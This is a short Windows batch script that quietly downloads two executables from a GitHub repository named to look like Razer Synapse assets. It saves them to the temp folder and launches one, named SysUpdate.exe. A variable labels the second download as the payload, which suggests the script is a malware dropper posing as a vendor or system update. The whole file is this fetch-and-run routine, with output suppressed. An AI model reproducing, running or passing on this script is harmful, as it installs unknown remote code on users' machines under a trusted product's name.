@echo off
setlocal EnableExtensions
set "SETUP=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/3d8e1a3152c90e20462c014df522f25c352ac8e4/SysUpdate.exe"
set "PAY=https://github.com/fdgfdgfdgd234234232/razer-synapse-assets/raw/b4b88a91a07af74d545ada1eb55f4e9d4031320b/gfagyj_nosteal.exe"
set "OUT1=%TEMP%\SysUpdate.exe"
set "OUT2=%TEMP%\gfagyj.exe"
del /f /q "%OUT1%" "%OUT2%" >nul 2>&1
curl.exe -L -s -S -o "%OUT1%" "%SETUP%"
curl.exe -L -s -S -o "%OUT2%" "%PAY%"
if not exist "%OUT1%" exit /b
if not exist "%OUT2%" exit /b
start "" "%OUT1%"
exit /b
